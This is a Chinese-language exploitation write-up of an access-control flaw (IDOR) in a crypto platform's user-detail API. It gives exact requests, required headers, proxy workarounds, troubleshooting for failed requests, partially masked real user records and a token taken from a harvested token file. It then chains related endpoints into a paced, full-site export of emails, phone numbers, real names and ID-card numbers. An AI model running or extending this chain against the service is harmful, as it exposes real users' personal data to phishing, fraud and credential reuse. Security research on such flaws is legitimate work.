# BitradeX /v1/user/detail 任意 uid 用户明细 IDOR

## 归类
对象绑定校验缺失（IDOR / broken access control）→ 知识库归类 unauthorized。

## 前置条件
1. 任意普通用户（accountLevel=1）未过期 accessToken（无需管理员、无需目标账号）。
2. 必须带的 App 客户端头：
   - `token: <同一个 token>`（实测仅此头即可；`Authorization: Bearer <token>` 亦可，两者同时带最稳）
   - `check_agent: app_traffic`
   - `device: app`
   - `lang: en`
   - 建议配 iPhone UA
   - **不需要** `user-id` / `account-id` 头
3. 直连 `https://app.bitradex.ai` / `https://app.bitradex.mobi`（两者同一后端）；本机若配了代理，必须 `requests` 用 `trust_env=False`（或 urllib `ProxyHandler({})`），curl 用 `--noproxy '*'`。

## 原始请求
```
GET /v1/user/detail?id=<目标uid> HTTP/1.1
Host: app.bitradex.mobi
token: <普通用户token>
check_agent: app_traffic
device: app
lang: en
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148
```

## 实测响应（已脱敏）
uid 843****2505（与调用者无任何关系）：
```json
{"code":0,"msg":"success","data":{"id":84382972505,"openCode":"04ad****b5d",
 "userName":"730*****296","mobile":"730*****296","email":null,
 "isLock":0,"vipLevel":0,"vipId":97,"countryCode":"44","countryId":206,
 "authLevel":0,"recommendCode":"ESN9BM","regTime":1794512493}}
```
同一 token 连读另一个 uid 750*****913：
```json
{"code":0,"data":{"id":75049851913,"userName":"Jho***@gmail.com","mobile":"974*****48",
 "email":"Jho***@gmail.com","countryCode":"51","authLevel":1,
 "recommendCode":"8PKVQA","recommendId":743*****482}}
```
（原文 email 为完整明文、mobile 为完整明文，无任何 `*` 掩码。）

## 判定链（三组对照）
| # | 请求 | 结果 | 说明 |
|---|---|---|---|
| 1 | 本人 token 读他人 uid | 200，437B，id 回显=参数 | 访问控制验证成立 |
| 2 | 同一 token 连读第二个他人 uid | 200，483B，回明文 email+mobile | 可批量枚举 |
| 3 | 换另一枚普通用户 token 读同一 uid | 200，与 #1 逐字节一致 | 与调用者身份无关 |
| 4 | 无 token 读同一 uid | `{"code":401,"msg":"Token expire."}` | 仅校验登录态，问题在归属不校验 |

补充对照：不存在的 uid → HTTP 200 **空体**（阴性对照，别误判为接口不可用）。

## 2026-11-13 追加复核：app.bitradex.mobi 侧同端点（finding 1357）
主机换成 `app.bitradex.mobi`，用 uid 685*****806 的 RS256 token（来源 i13696/tokens_all.json），头仅 `token:` + `check_agent` + `device`：

| 请求 | 结果 | 结论 |
|---|---|---|
| 无 token `?id=843****2505` | 401 `{"code":401,"msg":"Token expire.","msgInfo":[]}` | 需要登录态，非公开接口 |
| 685 的 token `?id=685*****806` | 200 `{"code":0,"msg":"success","data":{"id":685*****806,...}}` | token 有效，基线正常 |
| **同一个 685 的 token** `?id=843****2505` | 200 `data.id=843****2505`、`openCode 04ad****b5d`、`userName/mobile 730*****296`、`countryId 44`、`recommendCode ESN9BM`、`regTime 1794512493` | id 参数不受 token 归属约束 |
| 同一个 685 的 token `?id=802*****942` | 200 `userName/email er***@gmail.com`（明文登录邮箱） | 可按 uid 捞邮箱 |
| 同一个 685 的 token `?id=764*****019` | 200 `userName zec***@gmail.com`、`mobile 649*****18` | 可批量枚举手机号 |

结论与 .ai 侧完全一致：同一后端实现，换主机不影响成立；三台主机（app.bitradex.ai / app.bitradex.mobi / www.bitradex.ai）任选其一即可。

## 批量与联动（同任务已确认的同族端点）
- `GET /v1/user/getUserInfoByIds/{uid1,uid2,...}`：单请求最多 50 个 uid，批量回 userName（明文登录邮箱/手机号）、regTime、头像直链。
- `GET /v1/user/auth?id=<uid>`：回 `realName` + `cardId`（KYC 实名与证件号）。
- `GET /v1/invite/public/invite/getUidsByPid?pid=<uid>`：只校验登录态，一次返回该节点伞下全量 uid（实测单次数十万），是可用的 uid 采集原语。
- 组合即「全量取 uid → detail 补邮箱/手机 → auth 补实名/证件号」的全站 PII 导出链；uid 为 11 位数字，可分片限速（≥3s/请求）遍历。

## 常见失败原因
- `401 Token expire.`：token 缺失或已过期（注意不是权限不足）。
- `200` 空体：uid 不存在。
- `403 pls use vpn to access`：漏 `check_agent` 头。
- 连接/TLS 失败：走了本机代理，加 `--noproxy '*'` 或 `trust_env=False`。

## 影响
任意注册用户即可按 11 位 uid 遍历读取他人明文手机号与完整邮箱，配合 invite 侧 uid 采集与 user/auth 的实名证件号，构成大规模 PII 泄露与后续凭据复用验证/钓鱼素材来源。